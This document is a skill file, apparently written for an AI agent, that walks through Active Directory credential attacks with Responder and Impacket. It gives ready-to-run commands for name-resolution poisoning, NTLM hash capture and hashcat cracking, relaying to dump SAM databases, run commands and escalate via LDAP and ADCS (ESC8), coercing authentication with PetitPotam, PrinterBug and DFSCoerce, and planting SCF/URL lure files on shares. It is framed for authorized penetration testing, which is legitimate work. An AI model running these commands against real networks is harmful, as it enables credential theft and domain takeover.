---
name: responder-guide
description: >
  Responder for LLMNR/NBT-NS/mDNS poisoning, capturing NTLMv1/v2 hashes,
  analyze mode for passive listening, forcing authentication, Responder with
  ntlmrelayx chaining, MultiRelay, and custom Responder configuration.
  Use when using Responder for credential capture or NTLM relay setup.
---

# Responder Guide

## Purpose

Provide a practical reference for using Responder to poison name resolution
protocols, capture NTLM authentication hashes, and chain with relay tools
during authorized internal network penetration testing. Covers passive
analysis, active poisoning, relay integration, and operational considerations.

## Prerequisites

- Authorized internal network penetration test
- Linux attack host connected to the target network segment
- Responder installed (`apt install responder` or from GitHub)
- Root/sudo privileges for binding to privileged ports
- Impacket installed for ntlmrelayx and related tools
- Network interface with direct Layer 2 access to the target VLAN
- Understanding of NTLM authentication and name resolution protocols

## Core Workflow

### Phase 1 -- Passive Analysis

Listen without poisoning to understand traffic patterns and identify targets.

1. Start Responder in analyze mode to observe without interference:
   ```
   sudo responder -I eth0 -A
   ```
2. Monitor output for LLMNR, NBT-NS, and mDNS queries from hosts on the network.
3. Identify which hosts are making broadcast name resolution requests and what
   names they are querying -- these are potential poisoning targets.
4. Review the Responder logs directory for captured data:
   ```
   ls -la /usr/share/responder/logs/
   ```
5. Note the frequency of queries and the requesting hosts to estimate the
   likelihood of capturing credentials when active poisoning is enabled.
6. Check for existing SMB signing requirements which affect relay viability:
   ```
   nmap --script smb2-security-mode -p 445 10.10.10.0/24
   ```
   or using CrackMapExec:
   ```
   crackmapexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt
   ```

### Phase 2 -- Active LLMNR/NBT-NS/mDNS Poisoning

Enable poisoning to capture NTLM hashes from broadcast queries.

1. Start Responder with default poisoning enabled:
   ```
   sudo responder -I eth0 -wFb
   ```
   Flags: `-w` enables WPAD rogue proxy, `-F` forces NTLM auth on WPAD,
   `-b` enables HTTP basic auth downgrade.
2. For targeted poisoning with specific protocols:
   ```
   sudo responder -I eth0 -r -d
   ```
   Flags: `-r` enables NBT-NS responses for netbios wredir suffix,
   `-d` enables NBT-NS responses for domain suffix queries.
3. Captured hashes are stored in the logs directory:
   ```
   /usr/share/responder/logs/
   ```
   Files follow the naming pattern: `MODULE-NTLMv2-Client-IP.txt`
4. Monitor the console output for real-time hash captures.
5. Extract unique captured hashes for cracking:
   ```
   cat /usr/share/responder/logs/*NTLMv2*.txt | sort -u > ntlmv2_hashes.txt
   cat /usr/share/responder/logs/*NTLMv1*.txt | sort -u > ntlmv1_hashes.txt
   ```

### Phase 3 -- Hash Cracking

Crack captured NTLMv1 and NTLMv2 hashes offline.

1. Crack NTLMv2 hashes with hashcat:
   ```
   hashcat -m 5600 ntlmv2_hashes.txt /usr/share/wordlists/rockyou.txt
   ```
2. Crack NTLMv1 hashes with hashcat:
   ```
   hashcat -m 5500 ntlmv1_hashes.txt /usr/share/wordlists/rockyou.txt
   ```
3. Use rules for more effective cracking:
   ```
   hashcat -m 5600 ntlmv2_hashes.txt /usr/share/wordlists/rockyou.txt \
     -r /usr/share/hashcat/rules/best64.rule
   ```
4. For NTLMv1 without SSP, consider rainbow table or crack.sh submission
   to recover the full NT hash for pass-the-hash attacks.
5. Verify cracked credentials:
   ```
   crackmapexec smb 10.10.10.1 -u 'username' -p 'cracked_password' -d 'DOMAIN'
   ```

### Phase 4 -- NTLM Relay with ntlmrelayx

Chain Responder with Impacket ntlmrelayx to relay captured authentication.

1. Disable SMB and HTTP in Responder configuration to avoid port conflicts:
   Edit `/usr/share/responder/Responder.conf`:
   ```
   [Responder Core]
   ; Servers to start
   SQL = On
   SMB = Off
   RDP = On
   Kerberos = On
   FTP = On
   POP = On
   SMTP = On
   IMAP = On
   HTTP = Off
   HTTPS = Off
   DNS = On
   LDAP = On
   DCERPC = On
   WINRM = On
   ```
2. Start ntlmrelayx targeting hosts without SMB signing:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support
   ```
3. Start Responder with SMB and HTTP disabled:
   ```
   sudo responder -I eth0 -wFb
   ```
4. Relay with command execution on successful relay:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support \
     -c 'whoami /all' 2>&1 | tee relay_output.txt
   ```
5. Relay to dump SAM database from targets:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support --dump-sam
   ```
6. Relay with interactive SMB shell:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support -i
   ```
   Connect to the spawned shell: `nc 127.0.0.1 11000`
7. Relay to LDAP for domain escalation (requires targeting a DC):
   ```
   impacket-ntlmrelayx -t ldaps://10.10.10.1 --delegate-access
   ```
8. Relay to ADCS web enrollment (ESC8):
   ```
   impacket-ntlmrelayx -t http://ca.domain.local/certsrv/certfnsh.asp \
     -smb2support --adcs --template DomainController
   ```

### Phase 5 -- Forcing Authentication

Actively coerce NTLM authentication from specific targets.

1. Use PetitPotam to coerce authentication from a domain controller:
   ```
   python3 PetitPotam.py <listener-ip> <target-dc-ip>
   ```
2. Use PrinterBug (SpoolSample) to coerce authentication:
   ```
   python3 printerbug.py 'domain/user:password'@<target-ip> <listener-ip>
   ```
3. Use DFSCoerce for Distributed File System coercion:
   ```
   python3 dfscoerce.py -u 'user' -p 'password' -d 'domain.local' \
     <listener-ip> <target-ip>
   ```
4. Drop malicious files on writable shares to trigger authentication:
   ```
   # Create SCF file
   cat > capture.scf << 'SCFEOF'
   [Shell]
   Command=2
   IconFile=\\<listener-ip>\share\icon.ico
   [Taskbar]
   Command=ToggleDesktop
   SCFEOF
   ```
5. Create URL files for the same purpose:
   ```
   cat > @capture.url << 'URLEOF'
   [InternetShortcut]
   URL=http://not-used
   IconFile=\\<listener-ip>\share\icon.ico
   IconIndex=0
   URLEOF
   ```

### Phase 6 -- Custom Responder Configuration

Tune Responder behavior for specific engagement requirements.

1. The main configuration file is located at:
   ```
   /usr/share/responder/Responder.conf
   ```
2. Configure which servers to enable based on engagement needs.
3. Set a custom challenge for NTLMv1 downgrade to enable rainbow table cracking:
   ```
   [Responder Core]
   Challenge = 1122334455667788
   ```
4. Configure the WPAD proxy script for more targeted interception:
   Edit `/usr/share/responder/wpad/WPAD.html` to customize the proxy script.
5. Use Responder with a specific source IP when multihomed:
   ```
   sudo responder -I eth0 -e <specific-ip>
   ```
6. Enable verbose mode for debugging:
   ```
   sudo responder -I eth0 -v
   ```
7. Fingerprint client operating systems from captured data in the logs.

### Phase 7 -- MultiRelay and Advanced Chaining

Use MultiRelay for interactive shell access and advanced relay scenarios.

1. MultiRelay (legacy Responder tool) for interactive relay:
   ```
   python3 MultiRelay.py -t <target-ip> -u ALL
   ```
2. For modern engagements, prefer ntlmrelayx with SOCKS proxy:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support -socks
   ```
3. Use the SOCKS proxy with proxychains for tool chaining:
   ```
   # Add to /etc/proxychains.conf: socks4 127.0.0.1 1080
   proxychains crackmapexec smb <target-ip> -u '' -p '' --shares
   ```
4. Relay to multiple protocols simultaneously:
   ```
   impacket-ntlmrelayx -tf relay_targets.txt -smb2support \
     -wh <wpad-host> --delegate-access --escalate-user <user>
   ```

## Quick Reference

| Task | Command |
|------|---------|
| Analyze mode (passive) | `sudo responder -I eth0 -A` |
| Active poisoning | `sudo responder -I eth0 -wFb` |
| View captured hashes | `cat /usr/share/responder/logs/*NTLMv2*` |
| Crack NTLMv2 | `hashcat -m 5600 hashes.txt wordlist.txt` |
| Crack NTLMv1 | `hashcat -m 5500 hashes.txt wordlist.txt` |
| Generate relay list | `crackmapexec smb CIDR --gen-relay-list targets.txt` |
| NTLM relay (exec) | `impacket-ntlmrelayx -tf targets.txt -smb2support -c CMD` |
| NTLM relay (SAM dump) | `impacket-ntlmrelayx -tf targets.txt --dump-sam` |
| NTLM relay (SOCKS) | `impacket-ntlmrelayx -tf targets.txt -socks` |
| Relay to LDAPS | `impacket-ntlmrelayx -t ldaps://DC --delegate-access` |
| Relay to ADCS | `impacket-ntlmrelayx -t http://CA/certsrv/certfnsh.asp --adcs` |
| Coerce auth (PetitPotam) | `python3 PetitPotam.py LISTENER TARGET` |
| Coerce auth (PrinterBug) | `python3 printerbug.py DOMAIN/user:pass@TARGET LISTENER` |

## Constraints

- Only perform poisoning and relay on authorized internal networks
- Active poisoning can disrupt legitimate name resolution -- coordinate with the client
- WPAD poisoning may cause widespread browser proxy issues on the network
- Always run Responder in analyze mode first to assess impact before active poisoning
- SMB signing enforcement blocks relay attacks -- verify targets lack signing
- NTLMv2 hashes cannot be used for pass-the-hash; they must be cracked or relayed
- Relay attacks are time-sensitive -- the captured authentication must be forwarded before timeout
- Document all coercion techniques used and systems affected
- Clean up any dropped files (SCF, URL, LNK) from shares post-engagement
- Some coercion techniques (PetitPotam unauthenticated) may be patched -- verify before relying on them
- Responder logs contain sensitive credential material -- secure and destroy per engagement rules
